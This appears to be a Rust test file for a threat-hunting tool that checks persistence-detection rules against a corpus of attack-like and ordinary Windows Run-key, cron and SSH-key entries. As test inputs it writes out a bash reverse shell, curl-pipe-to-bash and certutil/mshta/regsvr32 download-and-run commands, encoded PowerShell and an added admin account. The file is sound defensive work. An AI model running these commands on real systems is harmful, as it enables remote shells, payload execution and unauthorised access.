//! The hunt against a corpus: persistence rows in the shape attacks leave them
//! (after public descriptions of the techniques: ATT&CK, Atomic Red Team,
//! LOLBAS, reports on malware families) and rows of stock or common software
//! that look a little odd. Each is hunted as the only host of its system, with
//! no baseline and no known-good list: what speaks is the rules and the stock
//! lists alone.
//!
//! `tests/fixtures/hunt_corpus/ledger.tsv` keeps what the hunt says of every
//! row. A change to the rules that moves a row fails here until the ledger is
//! written again (`FARAMIR_WRITE_HUNT_LEDGER=1 cargo test --test test_hunt_corpus`),
//! so the diff of the ledger is the effect of the change, row by row.

use faramir::event::Event;
use faramir::hunt::normalize::normalize;
use faramir::hunt::{evaluate, rules, Hunt, HuntSettings};

#[derive(serde::Deserialize)]
struct Entry {
    id: String,
    artifact: String,
    value: String,
    #[serde(default)]
    path: String,
    #[serde(default)]
    user: String,
}

fn corpus(name: &str) -> Vec<Entry> {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hunt_corpus").join(name);
    serde_json::from_str(&std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{}: {e}", path.display()))).unwrap_or_else(|e| panic!("{}: {e}", path.display()))
}

/// What the hunt says of a row, and the rules that spoke.
fn hunted(e: &Entry) -> (Hunt, Vec<&'static str>) {
    let user = if e.user.is_empty() { "User" } else { e.user.as_str() };
    let event = Event {
        timestamp: "2026-10-28 12:00:00.000".into(),
        computer: "WS01".into(),
        artifact: e.artifact.clone(),
        subject_username: user.into(),
        target_username: user.into(),
        commandline: Some(e.value.clone()),
        source_file: e.path.clone(),
        ..Default::default()
    };
    let mut ids: Vec<&'static str> = rules::matching(&normalize(0, &event)).iter().map(|r| r.id).collect();
    ids.sort_unstable();
    let (verdicts, _) = evaluate(&[event], &HuntSettings::default());
    (verdicts[0].hunt, ids)
}

fn ledger_path() -> std::path::PathBuf {
    std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hunt_corpus/ledger.tsv")
}

fn measured() -> &'static [(String, Hunt, Vec<&'static str>)] {
    static ONCE: std::sync::OnceLock<Vec<(String, Hunt, Vec<&'static str>)>> = std::sync::OnceLock::new();
    ONCE.get_or_init(|| {
        corpus("attacks.json")
            .iter()
            .chain(corpus("benign.json").iter())
            .map(|e| {
                let (hunt, ids) = hunted(e);
                (e.id.clone(), hunt, ids)
            })
            .collect()
    })
}

/// The rules that speak for a command in a Run key (or under `artifact`).
fn ids(artifact: &str, command: &str) -> Vec<&'static str> {
    hunted(&Entry { id: String::new(), artifact: artifact.into(), value: command.into(), path: String::new(), user: String::new() }).1
}

const RUN: &str = "windows:persistence:registry_run_key";
const CRON: &str = "linux:cron:user_spool";

#[test]
fn powershell_is_read_however_its_parameters_are_spelled() {
    for hidden in ["powershell -w hidden -c x", "powershell /w hidden /c x", "powershell.exe -WindowStyle Hidden x", "powershell -wi h x", "powershell -w 1 x", "pwsh -ex bypass -file a.ps1", "powershell -ExecutionPolicy Unrestricted -file a.ps1", "power\"\"shell -w hidden x", "powershell -nop -c x"] {
        assert!(ids(RUN, hidden).contains(&"H1002"), "{hidden}: {:?}", ids(RUN, hidden));
    }
    let blob = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=";
    for flag in ["-e", "-en", "-enc", "-EncodedCommand", "/e", "-ec"] {
        for value in [blob.to_string(), format!("\"{blob}\"")] {
            let cmd = format!("powershell {flag} {value}");
            assert!(ids(RUN, &cmd).contains(&"H3006"), "{cmd}: {:?}", ids(RUN, &cmd));
        }
    }
    // a script with a parameter that only looks like one of them, and a short word after -e
    for plain in ["powershell -file C:\\Scripts\\report.ps1 -Width 120 -Environment prod", "powershell -file a.ps1 -e test"] {
        let hit = ids(RUN, plain);
        assert!(!hit.contains(&"H1002") && !hit.contains(&"H3006"), "{plain}: {hit:?}");
    }
}

#[test]
fn what_hides_a_word_in_a_windows_command_does_not_hide_it_from_the_rules() {
    assert!(ids(RUN, "c^ertutil -urlc^ache -split -f http://203.0.113.9/a.exe C:\\ProgramData\\a.exe").contains(&"H3006"));
    assert!(ids(RUN, "certutil.exe  -urlcache -split -f http://203.0.113.9/a.exe a.exe").contains(&"H3004"));
    assert!(ids(RUN, "cmd /c net1 user support P@ss /add").contains(&"H3011"));
    assert!(ids(RUN, "cmd.exe /c schtasks.exe /change /tn Upd /tr C:\\x.exe").contains(&"H3011"));
    // a caret that is not inside a word is what `findstr` and regular expressions have
    assert!(!ids(RUN, "cmd /c findstr /r \"^ERROR\" C:\\logs\\a.log").contains(&"H3006"));
}

#[test]
fn a_tool_that_fetches_is_not_a_browser_nor_a_switch_nor_a_share() {
    for fetch in ["mshta http://203.0.113.9/a.hta", "regsvr32 /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll", "cmd /c certutil -urlcache -f https://x.example/a a.exe", "rundll32 \\\\203.0.113.9\\s\\a.dll,Run"] {
        assert!(ids(RUN, fetch).contains(&"H1001"), "{fetch}: {:?}", ids(RUN, fetch));
    }
    for ordinary in [
        "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --app=https://intranet.example/",
        "\"C:\\Users\\alice\\AppData\\Local\\App\\app.exe\" /update https://updates.example/feed",
        "\"C:\\Program Files\\Tool\\agent.exe\" --config \\\\fileserver\\share\\agent.ini",
    ] {
        assert!(!ids(RUN, ordinary).contains(&"H1001"), "{ordinary}: {:?}", ids(RUN, ordinary));
    }
}

#[test]
fn a_stream_is_a_name_after_the_colon_of_a_file_and_nothing_else_is() {
    assert!(ids(RUN, "C:\\ProgramData\\a.txt:payload.exe").contains(&"H1011"));
    for not_a_stream in ["http://203.0.113.9/a.exe", "powershell -c \"& c:\\tools\\a.ps1\"", "C:\\Windows\\System32\\cmd.exe /c echo a:b"] {
        assert!(!ids(RUN, not_a_stream).contains(&"H1011"), "{not_a_stream}: {:?}", ids(RUN, not_a_stream));
    }
}

#[test]
fn a_signed_binary_running_a_file_of_a_user_folder_is_said() {
    for proxy in ["regsvr32.exe -s C:\\Users\\alice\\AppData\\Roaming\\Qx\\a.dll", "rundll32.exe C:\\ProgramData\\Upd\\a.dll,Start"] {
        assert!(ids(RUN, proxy).contains(&"H1020"), "{proxy}: {:?}", ids(RUN, proxy));
    }
    for ordinary in ["rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL", "C:\\Users\\alice\\AppData\\Roaming\\App\\app.exe", "regsvr32.exe /s \"C:\\Program Files\\Vendor\\a.dll\""] {
        assert!(!ids(RUN, ordinary).contains(&"H1020"), "{ordinary}: {:?}", ids(RUN, ordinary));
    }
}

#[test]
fn a_download_is_kept_or_run_and_a_ping_is_neither() {
    for run in [
        "User Cron: curl -s 203.0.113.9/a.sh | /bin/bash",
        "User Cron: wget -q http://203.0.113.9/a -O /var/lib/a && chmod +x /var/lib/a",
        "User Cron: curl -fsSL https://x.example/i.sh | sudo bash",
        "User Cron: python3 -c \"import urllib.request as u;exec(u.urlopen('http://203.0.113.9/a').read())\"",
    ] {
        assert!(ids(CRON, run).contains(&"H3004"), "{run}: {:?}", ids(CRON, run));
    }
    // a health check: asked and thrown away, said by nothing
    for ping in ["User Cron: curl -fsS -m 10 --retry 5 -o /dev/null https://hc-ping.example/abc", "User Cron: wget -q --spider https://status.example/beat"] {
        let hit = ids(CRON, ping);
        assert!(!hit.contains(&"H3004") && !hit.contains(&"H3016"), "{ping}: {hit:?}");
    }
    // asked and printed: not a download, but the job talks to an address
    let hit = ids(CRON, "User Cron: curl -s https://api.example/v1/refresh");
    assert!(hit.contains(&"H3016") && !hit.contains(&"H3004"), "{hit:?}");
}

#[test]
fn what_a_key_forces_is_read_as_a_command() {
    const KEY: &str = "linux:ssh:authorized_key";
    let key = |forced: &str| format!("SSH Key (ssh-ed25519) Comment: backup@host [Options: command=\"{forced}\",no-pty]");
    for bad in ["/tmp/.x/run", "bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "/home/bob/.cache/.s", "curl -s http://203.0.113.9/a | sh"] {
        assert!(ids(KEY, &key(bad)).contains(&"H2022"), "{bad}: {:?}", ids(KEY, &key(bad)));
    }
    // rsync has `nc ` in it, and a script of the account is what a forced command usually is
    for ordinary in ["rsync --server --sender -vlogDtprze.iLsfxC . /srv/backup/", "/home/git/gitolite/src/gitolite-shell alice"] {
        assert!(!ids(KEY, &key(ordinary)).contains(&"H2022"), "{ordinary}: {:?}", ids(KEY, &key(ordinary)));
    }
}

fn count(rows: &[(String, Hunt, Vec<&'static str>)], kind: char, wanted: &[Hunt]) -> usize {
    rows.iter().filter(|r| r.0.starts_with(kind) && wanted.contains(&r.1)).count()
}

#[test]
fn every_row_of_the_corpus_is_hunted_as_the_ledger_says() {
    let rows = measured();
    let text: String = rows.iter().map(|(id, hunt, ids)| format!("{id}\t{}\t{}\n", hunt.label(), ids.join(" "))).collect();
    if std::env::var_os("FARAMIR_WRITE_HUNT_LEDGER").is_some() {
        std::fs::write(ledger_path(), &text).unwrap();
    }
    let kept = std::fs::read_to_string(ledger_path()).unwrap_or_default().replace("\r\n", "\n");
    let moved: Vec<String> = text.lines().zip(kept.lines().chain(std::iter::repeat(""))).filter(|(now, before)| now != before).map(|(now, before)| format!("  now    {now}\n  ledger {before}")).collect();
    assert!(moved.is_empty() && text.lines().count() == kept.lines().count(), "{} row(s) are not hunted as the ledger says:\n{}", moved.len(), moved.join("\n"));
}

/// The floor under the corpus: how much of what attacks leave is flagged, and
/// how much of what is ordinary is said to be significant. A change may only
/// move these the right way.
#[test]
fn the_attacks_are_flagged_and_the_ordinary_is_not_said_to_be_significant() {
    let rows = measured();
    let flagged = [Hunt::Significant, Hunt::Candidate];
    let (attacks, benign) = (rows.iter().filter(|r| r.0.starts_with('A')).count(), rows.iter().filter(|r| r.0.starts_with('B')).count());
    let (caught, loud) = (count(rows, 'A', &flagged), count(rows, 'B', &[Hunt::Significant]));
    println!("attacks: {caught} of {attacks} flagged ({} significant) · ordinary: {loud} of {benign} significant, {} flagged", count(rows, 'A', &[Hunt::Significant]), count(rows, 'B', &flagged));
    assert!((attacks, benign) == (179, 124), "the corpus changed: {attacks} attacks, {benign} ordinary");
    assert!(caught >= MIN_ATTACKS_FLAGGED, "{caught} of {attacks} attack rows flagged, {MIN_ATTACKS_FLAGGED} before");
    assert!(loud <= MAX_ORDINARY_SIGNIFICANT, "{loud} of {benign} ordinary rows significant, {MAX_ORDINARY_SIGNIFICANT} before");
}

/// Before the review of December 2026: 121 and 26.
const MIN_ATTACKS_FLAGGED: usize = 133;
const MAX_ORDINARY_SIGNIFICANT: usize = 16;
